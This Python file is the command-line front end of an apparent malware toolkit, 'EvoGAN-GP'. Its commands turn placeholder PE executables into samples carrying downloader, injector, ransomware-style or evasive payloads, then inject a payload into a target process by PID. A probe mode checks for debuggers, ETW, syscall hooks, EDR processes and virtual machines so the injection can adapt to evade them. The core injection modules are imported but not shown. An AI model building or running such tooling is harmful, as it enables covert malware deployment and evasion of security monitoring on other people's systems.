#!/usr/bin/env python3
"""
EvoGAN-GP v2.0 Phase 2 - Complete Integration
Usage: python cli.py <command> [options]
"""

import argparse
import sys
import os
from pathlib import Path

# Add parent to path for imports
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from chaff_fixer import ChaffFixer
from adaptive_injector import AdaptiveInjector

def main():
    parser = argparse.ArgumentParser(
        description='EvoGAN-GP v2.0 Phase 2: Chaff Fixer + Adaptive Injector'
    )
    subparsers = parser.add_subparsers(dest='command', help='Available commands')
    
    # Fix command
    fix_parser = subparsers.add_parser('fix', help='Fix chaff PE samples')
    fix_parser.add_argument('input', help='Input PE file or directory')
    fix_parser.add_argument('-o', '--output', required=True, help='Output file/directory')
    fix_parser.add_argument('-t', '--type', default='downloader',
                          choices=['downloader', 'injector', 'ransomware_sim', 'evasive'],
                          help='Payload type to inject')
    fix_parser.add_argument('--batch', action='store_true', 
                          help='Process directory of samples')
    
    # Inject command
    inject_parser = subparsers.add_parser('inject', help='Execute adaptive injection')
    inject_parser.add_argument('pid', type=int, help='Target process ID')
    inject_parser.add_argument('payload', help='Payload executable path')
    inject_parser.add_argument('--technique', help='Force specific technique')
    inject_parser.add_argument('--probe-only', action='store_true',
                              help='Only probe environment, do not inject')
    
    # Pipeline command (fix + inject)
    pipeline_parser = subparsers.add_parser('pipeline', 
                                           help='Full pipeline: fix then inject')
    pipeline_parser.add_argument('input', help='Input chaff PE')
    pipeline_parser.add_argument('pid', type=int, help='Target PID')
    pipeline_parser.add_argument('-t', '--type', default='injector',
                               choices=['downloader', 'injector', 'evasive'])
    
    args = parser.parse_args()
    
    if not args.command:
        parser.print_help()
        sys.exit(1)
    
    # Execute command
    if args.command == 'fix':
        run_fix(args)
    elif args.command == 'inject':
        run_inject(args)
    elif args.command == 'pipeline':
        run_pipeline(args)

def run_fix(args):
    """Run chaff fixer"""
    try:
        fixer = ChaffFixer(payload_type=args.type)
    except ValueError as e:
        print(f"[-] Error: {e}")
        sys.exit(1)
    
    if args.batch:
        # Batch processing
        input_path = Path(args.input)
        if not input_path.exists():
            print(f"[-] Error: Input directory not found: {args.input}")
            sys.exit(1)
        
        if not input_path.is_dir():
            print(f"[-] Error: Input path is not a directory: {args.input}")
            sys.exit(1)
        
        files = list(input_path.glob('*.exe'))
        if not files:
            print(f"[-] Error: No .exe files found in {args.input}")
            sys.exit(1)
        
        print(f"[*] Processing {len(files)} files...")
        
        output_path = Path(args.output)
        output_path.mkdir(parents=True, exist_ok=True)
        
        results = []
        
        for f in files:
            out = output_path / f.name.replace('.exe', '_fixed.exe')
            try:
                result = fixer.fix_pe(str(f), str(out))
                results.append((f, result))
                status = "✓" if result['success'] else "✗"
                print(f"{status} {f.name}")
            except Exception as e:
                print(f"✗ {f.name}: {e}")
                results.append((f, {'success': False, 'error': str(e)}))
        
        # Summary
        success = sum(1 for _, r in results if r.get('success', False))
        print(f"\n[+] Fixed {success}/{len(results)} samples")
    else:
        # Single file - validate inputs
        input_path = Path(args.input)
        if not input_path.exists():
            print(f"[-] Error: Input file not found: {args.input}")
            sys.exit(1)
        
        if not input_path.is_file():
            print(f"[-] Error: Input path is not a file: {args.input}")
            sys.exit(1)
        
        # Create output directory if needed
        output_path = Path(args.output)
        output_path.parent.mkdir(parents=True, exist_ok=True)
        
        try:
            result = fixer.fix_pe(args.input, args.output)
        except Exception as e:
            print(f"[-] Error during fix: {e}")
            sys.exit(1)
        
        print(f"\n{'='*50}")
        print("RESULTS")
        print(f"{'='*50}")
        print(f"Success: {result['success']}")
        
        if not result['success']:
            print(f"Error: {result.get('error', 'Unknown error')}")
            sys.exit(1)
        
        print(f"Was chaff: {result.get('was_chaff', 'unknown')}")
        print(f"Fixes: {', '.join(result.get('fixes_applied', []))}")
        
        if result.get('verification'):
            v = result['verification']
            print(f"\nVerification:")
            print(f"  Valid PE: {v['valid']}")
            print(f"  Architecture: {v.get('machine', 'unknown')}")
            print(f"  Malicious APIs: {len(v.get('malicious_apis', []))}")
            for api in v.get('malicious_apis', [])[:5]:
                print(f"    - {api}")

def run_inject(args):
    """Run adaptive injector"""
    # Validate PID
    if args.pid <= 0 or args.pid > 65535:
        print(f"[-] Error: Invalid PID: {args.pid}")
        sys.exit(1)
    
    # Validate payload if not probe-only
    if not args.probe_only:
        payload_path = Path(args.payload)
        if not payload_path.exists():
            print(f"[-] Error: Payload not found: {args.payload}")
            sys.exit(1)
        
        if not payload_path.is_file():
            print(f"[-] Error: Payload path is not a file: {args.payload}")
            sys.exit(1)
    
    try:
        injector = AdaptiveInjector()
    except Exception as e:
        print(f"[-] Error initializing injector: {e}")
        sys.exit(1)
    
    if args.probe_only:
        try:
            profile = injector.probe_environment()
            print(f"\nEnvironment Profile:")
            print(f"  Scrutiny Level: {profile.scrutiny_level.name}")
            print(f"  Debugger: {profile.debugger_present}")
            print(f"  ETW: {profile.etw_enabled}")
            print(f"  Syscall Hooks: {profile.syscall_hooks_detected}")
            print(f"  EDR Processes: {profile.edr_processes}")
            print(f"  VM Detected: {profile.vm_detected}")
        except Exception as e:
            print(f"[-] Error during probe: {e}")
            sys.exit(1)
        return
    
    try:
        success = injector.execute(args.pid, args.payload, args.technique)
        print(f"\n[{'+' if success else '-'}] Injection {'succeeded' if success else 'failed'}")
        if not success:
            sys.exit(1)
    except Exception as e:
        print(f"[-] Error during injection: {e}")
        sys.exit(1)

def run_pipeline(args):
    """Full pipeline: fix chaff then inject"""
    print("[*] Phase 2 Pipeline: Fix -> Inject")
    
    # Validate inputs
    input_path = Path(args.input)
    if not input_path.exists():
        print(f"[-] Error: Input file not found: {args.input}")
        sys.exit(1)
    
    if not input_path.is_file():
        print(f"[-] Error: Input path is not a file: {args.input}")
        sys.exit(1)
    
    if args.pid <= 0 or args.pid > 65535:
        print(f"[-] Error: Invalid PID: {args.pid}")
        sys.exit(1)
    
    # Step 1: Fix
    fixed_path = str(input_path).replace('.exe', '_fixed.exe')
    
    try:
        fixer = ChaffFixer(payload_type=args.type)
        fix_result = fixer.fix_pe(args.input, fixed_path)
    except Exception as e:
        print(f"[-] Error during fix: {e}")
        sys.exit(1)
    
    if not fix_result.get('success', False):
        print(f"[-] Fix failed: {fix_result.get('error', 'Unknown error')}")
        sys.exit(1)
    
    print(f"[+] Fixed sample ready: {fixed_path}")
    
    # Step 2: Inject
    try:
        injector = AdaptiveInjector()
        success = injector.execute(args.pid, fixed_path)
    except Exception as e:
        print(f"[-] Error during injection: {e}")
        sys.exit(1)
    
    if success:
        print(f"[+] Pipeline complete: {args.input} -> {args.pid}")
    else:
        print("[-] Injection failed")
        sys.exit(1)

if __name__ == "__main__":
    main()